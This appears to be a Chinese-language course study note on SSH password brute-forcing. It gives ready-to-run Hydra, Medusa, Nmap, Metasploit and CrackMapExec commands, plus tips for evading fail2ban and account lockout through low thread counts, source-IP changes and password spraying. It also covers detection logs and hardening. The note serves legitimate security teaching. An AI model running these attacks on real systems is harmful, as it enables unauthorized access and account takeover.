---
published: 2026-12-15
tags:
  - 上课
title: SSH 暴力破解
category: 渗透测试
---

**SSH 暴力破解复习笔记**

**一句话记忆**：SSH 爆破不是漏洞，而是**针对 22/tcp（或非标准端口）的密码认证接口做凭证猜测**。它没有 Web 表单的 CSRF Token、没有页面长度变化，**成功标志是服务端返回认证成功并建立加密会话**。最大的现实障碍不是技术，而是 **fail2ban / 账号锁定 / 仅允许公钥认证**。

---

### 一、基础档案（考试速查）

| 项目 | 内容 |
|---|---|
| **性质** | **弱口令 / 凭证猜测攻击**，不是 CVE，不是协议实现漏洞 |
| **默认端口** | **22/tcp**；可改为非标准端口，工具需用 `-s` / `-p` 指定 |
| **认证方式** | `password`、`publickey`、`keyboard-interactive`；爆破主要针对 **password / keyboard-interactive** |
| **爆破前提** | 目标允许密码认证；若 `PasswordAuthentication no` 且只允许公钥，**密码爆破无效** |
| **成功标志** | Hydra 输出 `login:... password:...`；Medusa 输出 `ACCOUNT FOUND`；MSF 输出 `[+] SSH login successful`；服务端日志出现 `Accepted password for <user> from <IP>` |
| **主要风险** | **fail2ban 封禁、PAM 账号锁定、日志告警、高并发导致连接被拒** |
| **典型字典** | 用户名：`admin`、`root`、`user`、`test`、`ubuntu`、`pi` 等；密码：`rockyou.txt`、常见弱口令 |
| **检测日志** | Linux：`/var/log/auth.log`（Debian/Ubuntu）、`/var/log/secure`（RHEL/CentOS）、`journalctl -u ssh` |
| **防御核心** | 禁用密码认证改用密钥、禁 root 登录、fail2ban、AllowUsers 白名单、限源 IP、强密码、MFA |

---

### 二、原理：为什么 SSH 爆破“直接但容易撞墙”

SSH 是加密协议，但**认证阶段仍然是“用户名 + 密码”的挑战-响应**。工具与正常 SSH 客户端没有本质区别：建立 TCP 连接、协商加密、提交用户名和密码，根据服务端返回判断是否成功。因此：

- **无 CSRF、无 Cookie、无浏览器同源策略**，工具可直接对接协议；
- **成功响应是协议层的认证成功**，不是 HTTP 302 或页面长度变化；
- **失败响应通常是 `Permission denied` / `Authentication failed`**，工具据此继续尝试；
- 一旦目标启用 **fail2ban**，同一 IP 的高频失败会在阈值后触发封禁，爆破会“越打越连不上”；
- 若目标只允许 **公钥认证**，密码字典再大也不会成功，需要转向私钥泄露、密钥复用或其它入口。

**用户名枚举**：OpenSSH 较新版本不会直接返回“用户不存在”与“密码错误”的明显差异，但日志中会出现 `Failed password for invalid user`，可用于审计；爆破时大量无效用户名会产生明显噪声。

---

### 三、手动流程（Hydra 为主）

**Step 1：确认端口与 SSH 版本**

```bash
nmap -sV -p22 <靶机IP>
```

非标准端口时用 `-p <端口>`。可加 `--script ssh-hostkey,ssh2-enum-algos` 获取主机密钥与算法信息。

**Step 2：准备字典**

```bash
# 用户名
printf "root\nadmin\nuser\ntest\nubuntu\n" > users.txt
# 密码
gunzip /usr/share/wordlists/rockyou.txt.gz 2>/dev/null
```

**Step 3：Hydra 爆破**

```bash
# 单用户 + 密码字典
hydra -l root -P /usr/share/wordlists/rockyou.txt -s 22 -t 4 -f -V ssh://<靶机IP>

# 用户名 + 密码双字典
hydra -L users.txt -P passwords.txt -t 4 -f ssh://<靶机IP>
```

**关键参数**：`-t 4` 控制并发（**SSH 建议低线程**，避免触发 fail2ban）；`-f` 找到第一组有效凭据即停止；`-V` 显示每次尝试；`-s` 指定非标准端口。

**Step 4：验证登录**

```bash
ssh -p 22 <user>@<靶机IP>
```

成功即进入远程 shell。若端口非标准，必须加 `-p`。

---

### 四、其它工具

**Medusa**

```bash
medusa -h <靶机IP> -U users.txt -P passwords.txt -M ssh -t 4 -f
```

模块名是 **`ssh`**；`-f` 找到有效凭据后停止；`-t` 控制线程。

**Nmap `ssh-brute`**

```bash
nmap -p22 --script ssh-brute --script-args userdb=users.txt,passdb=passwords.txt <靶机IP>
```

适合低噪声探测；可加 `brute.firstonly=true` 找到第一组即停。

**Metasploit：`auxiliary/scanner/ssh/ssh_login`**

```text
use auxiliary/scanner/ssh/ssh_login
set RHOSTS <靶机IP>
set USER_FILE users.txt
set PASS_FILE passwords.txt
set STOP_ON_SUCCESS true
set VERBOSE true
set THREADS 4
run
```

**关键点**：这是**辅助模块**，默认用于验证凭据；如需建立交互式会话，可设置 **`CreateSession true`**。成功输出类似 `[+] <IP>:22 - SSH login successful`。若只做纯验证，可关闭会话建立以降低噪声。另有 `ssh_login_pubkey` 用于**私钥认证**场景，不是密码爆破。

**CrackMapExec / NetExec**

```bash
crackmapexec ssh <靶机IP> -u users.txt -p passwords.txt
```

适合内网批量验证，但同样会快速产生失败日志，需控制速率。

---

### 五、结果判断与常见障碍

**成功判断**

- Hydra：`[22][ssh] host: <IP> login: <user> password: <pass>`
- Medusa：`ACCOUNT FOUND: [ssh] Host: <IP> User: <user> Password: <pass> [SUCCESS]`
- MSF：`[+] SSH login successful`
- 服务端日志：`Accepted password for <user> from <IP> port ... ssh2`

**常见障碍**

| 障碍 | 表现 | 应对 |
|---|---|---|
| **fail2ban** | 爆破中途连接超时/被拒 | 降低线程、增加延迟、换源 IP、先确认封禁策略 |
| **仅公钥认证** | 所有密码均失败 | 密码爆破无效，转向私钥泄露/密钥复用 |
| **PAM 账号锁定** | 目标账号被锁 | 使用密码喷洒（少量密码试多用户）而非单用户穷举 |
| **非标准端口** | 22 连接失败 | `nmap -p-` 发现真实端口，工具加 `-s`/`-p` |
| **root 禁止登录** | root 密码正确也失败 | 换普通用户，再提权 |

---

### 六、检测与防御（考试高频）

**检测侧**

- `/var/log/auth.log` 或 `/var/log/secure` 中大量 **`Failed password for <user> from <IP>`**；
- 同一源 IP 在短时间内尝试**多个用户名**或**多个密码**；
- 出现 **`Failed password for invalid user`** 说明在枚举/尝试不存在用户；
- `Accepted password` 后紧接着异常登录时间、来源 IP 变化，需告警；
- `journalctl -u ssh` 可集中查看；集中式日志/SIEM 对 22 端口失败认证做阈值告警。

**防御侧**

- **禁用密码认证**：`PasswordAuthentication no`，改用公钥；
- **禁止 root 直接登录**：`PermitRootLogin no`；
- **fail2ban**：对多次失败源 IP 自动封禁；
- **AllowUsers / AllowGroups** 白名单，限制可登录账号；
- **限源 IP**：防火墙只允许管理网段访问 22；
- **强密码 + MFA**；修改默认端口只能降噪，**不是根本防御**；
- 监控私钥泄露与密钥复用，定期轮换。

---

### 七、考前速记卡片

> **SSH 爆破 = 撞 22/tcp 的密码认证接口。无 CSRF、无页面长度信号，成功标志是认证成功并建立会话。**
>
> - 端口：**22/tcp**，非标准用 `-s` / `-p`；先 `nmap -sV` 确认
> - **Hydra**：`hydra -l user -P pass.txt -t 4 -f ssh://IP`；双字典 `-L` + `-P`
> - **Medusa**：`-M ssh`；**Nmap**：`--script ssh-brute`；**MSF**：`auxiliary/scanner/ssh/ssh_login`
> - MSF 是**辅助模块**，纯验证可不建会话；需交互设 `CreateSession true`
> - 成功标志：Hydra `login/password`；Medusa `ACCOUNT FOUND`；MSF `SSH login successful`；日志 `Accepted password`
> - 最大障碍：**fail2ban / 账号锁定 / 仅公钥认证**；低线程 `-t 4`，必要时密码喷洒
> - 检测：`auth.log` / `secure` 中大量 `Failed password`、`invalid user`、单源 IP 多用户/多密码
> - 防御：**`PasswordAuthentication no` + `PermitRootLogin no` + fail2ban + AllowUsers + 限源 + MFA**
> - 易错：**SSH 爆破不是漏洞利用**；**改端口不是防御**；**只允许公钥时密码爆破无效**；**root 被禁登录时 root 密码正确也进不去**。